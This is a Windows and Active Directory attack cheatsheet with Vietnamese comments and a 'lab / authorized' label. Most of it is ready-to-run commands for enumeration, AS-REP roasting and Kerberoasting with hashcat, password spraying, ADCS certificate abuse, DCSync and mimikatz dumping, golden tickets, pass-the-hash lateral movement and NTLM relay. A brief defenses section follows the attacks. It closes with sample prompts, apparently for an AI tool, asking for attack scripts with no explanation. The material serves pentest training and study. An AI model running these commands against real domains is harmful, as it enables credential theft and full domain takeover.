# 14 — Windows & Active Directory Cheatsheet (lab / authorized)

## 1. Enumeration without credentials

```bash
# SMB / LDAP / WinRM
nxc smb <dc> -u '' -p ''                       # netexec (crackmapexec)
enum4linux-ng -A <dc>
ldapsearch -x -H ldap://<dc> -s base namingcontexts
rpcclient -U '' -N <dc> -c "enumdomusers"
# user enum qua kerberos
kerbrute userenum --dc <dc> -d <domain> SecLists/Usernames/top-usernames-shortlist.txt
# nmap scripts
nmap -Pn -p 88,389,445,636,3268 --script "ldap-rootdse,smb-os-discovery" <dc>
```

## 2. With credentials / hash (domain user)

```bash
nxc smb <dc> -u user -p 'pass' --users --groups --shares --loggedon-users
nxc ldap <dc> -u user -p 'pass' --asreproast asrep.txt --kerberoasting kerb.txt
bloodhound-python -u user -p 'pass' -d <domain> -ns <dc> -c All     # hoặc SharpHound.exe
# AS-REP roast (user không cần preauth)
impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <dc> -no-pass -format hashcat
hashcat -m 18200 asrep.txt SecLists/Passwords/Leaked-Databases/rockyou.txt
# Kerberoast (SPN)
impacket-GetUserSPNs <domain>/user:pass -dc-ip <dc> -request -outputfile kerb.txt
hashcat -m 13100 kerb.txt SecLists/Passwords/Leaked-Databases/rockyou.txt
# password spray (cẩn thận lockout policy)
nxc smb <dc> -u users.txt -p 'Winter2026!' --continue-on-success
```

## 3. BloodHound → privesc paths

| Edge | Meaning | Exploitation |
|---|---|---|
| `GenericAll` / `GenericWrite` on a user | change password / set SPN | `Set-DomainUserPassword`, `setspn` → Kerberoast |
| `WriteDACL` | grant yourself rights | `Add-DomainObjectAcl -Rights DCSync` |
| `ForceChangePassword` | reset password without knowing the old one | `Set-DomainUserPassword` |
| `AddMember` | add to a privileged group | `net group "Domain Admins" user /add /domain` |
| `AllExtendedRights` | DCSync / reset | `secretsdump.py` |
| `WriteOwner` | take ownership of the object | `Set-DomainObjectOwner` |
| `Unconstrained Delegation` | coax another user's TGT onto the host | `Rubeus monitor /interval:5 /nowrap` + printerbug/PetitPotam |
| `Constrained Delegation` | borrow rights | `impacket-getST -spn ...` |
| `RBCD` | edit msDS-AllowedToActOnBehalfOfOtherIdentity | `rbcd-attack`, `addcomputer.py` |
| `GPO` write | edit a GPO → run commands on machines in the OU | `pygpoabuse` |

## 4. ADCS (Certificate Services)

```bash
certipy find -u user@domain -p pass -dc-ip <dc> -vulnerable -stdout
certipy req -u user@domain -p pass -ca <CA> -template <Template> -upn administrator@domain -dc-ip <dc>
certipy auth -pfx administrator.pfx -dc-ip <dc>
```

- **ESC1:** template allows `ENROLLEE_SUPPLIES_SUBJECT` + client auth → request a cert for admin.
- **ESC2/ESC3:** Any Purpose / Enrollment Agent → request a cert on behalf of.
- **ESC4:** template ACL writable → turn it into ESC1.
- **ESC6:** `EDITF_ATTRIBUTESUBJECTALTNAME2` → arbitrary SAN.
- **ESC7:** CA management ACL → issue a cert.
- **ESC8:** HTTP enrollment + NTLM relay (`ntlmrelayx.py -t http://<ca>/certsrv/`).

## 5. DCSync & secret dumping

```bash
impacket-secretsdump <domain>/user:pass@<dc> -just-dc-ntlm
impacket-secretsdump -hashes :<ntlm> <domain>/user@<dc>
# mimikatz
lsadump::dcsync /domain:<domain> /user:krbtgt
sekurlsa::logonpasswords ; lsadump::sam ; lsadump::lsa /patch
# sau khi có DA: golden ticket
kerberos::golden /domain:<d> /sid:<SID> /krbtgt:<hash> /user:fake /id:500 /ptt
```

- Vault/LAPS: `nxc ldap -u user -p pass --laps`; read `ms-Mcs-AdmPwd` / `msLAPS-Password`.
- `gMSA`: read `msDS-ManagedPassword` if permitted.

## 6. Lateral movement

```bash
# WinRM
evil-winrm -i <host> -u user -p pass
nxc winrm <host> -u user -p pass
# SMB psexec/wmiexec/smbexec (cần admin)
impacket-psexec <domain>/admin:pass@<host>
impacket-wmiexec <domain>/admin@<host> -hashes :<ntlm>
# WMI / PsExec qua nxc
nxc smb <host> -u admin -p pass -x 'whoami'
# relay NTLM
impacket-ntlmrelayx.py -tf targets.txt -smb2support
responder -I eth0 -rdwv
```

## 7. Tools & labs

- **Tools:** impacket, netexec/crackmapexec, BloodHound/SharpHound, Rubeus, certipy, mimikatz, PowerView/Powerview.py, Responder, ntlmrelayx, kerbrute, evil-winrm, PrivExchange, PetitPotam, Coercer.
- **Labs:** GOAD (Game of Active Directory), HTB Academy AD path, TryHackMe AD rooms, DVAD, DetectionLab.

## 8. Defenses (for build teams)

- Tiering: DA/DC never log in to workstations; separate jump hosts.
- Disable RC4 (krbtgt AES only), rotate krbtgt twice, LAPS/gMSA for local admin, lock down ADCS (ESC8 = disable HTTP enrollment / EPA), audit ACLs on sensitive objects.
- Enable Kerberos armoring, LDAP signing + channel binding, SMB signing.
- Monitoring: 4768/4769 (RC4), 4624 type 3/9, 4662 (DCSync), 5136 (ACL), 4765/4766; Defender for Identity / alerts on BloodHound-like LDAP query bursts.
- Password policy: block easy spraying, sensible lockout, MFA for VPN/RDP.

## 9. Sample prompts for GAUGE

```
Mình có cred domain user u1:Pass và DC 10.10.10.5, domain CORP.LOCAL.
Viết script Bash/Python chạy tuần tự: nxc ldap enum, AS-REP roast, kerberoast,
lưu hash vào file; sau đó chọn user Kerberoastable mạnh nhất và chuẩn bị lệnh hashcat.
Chỉ lệnh và code, không giải thích.
```

```
Có ảnh chụp BloodHound: user u2 có GenericAll trên group Backup Operators và WriteDACL trên OU Helpdesk.
Viết các bước Powerview.py khai thác tới DCSync, kèm lệnh kiểm chứng từng bước.
```
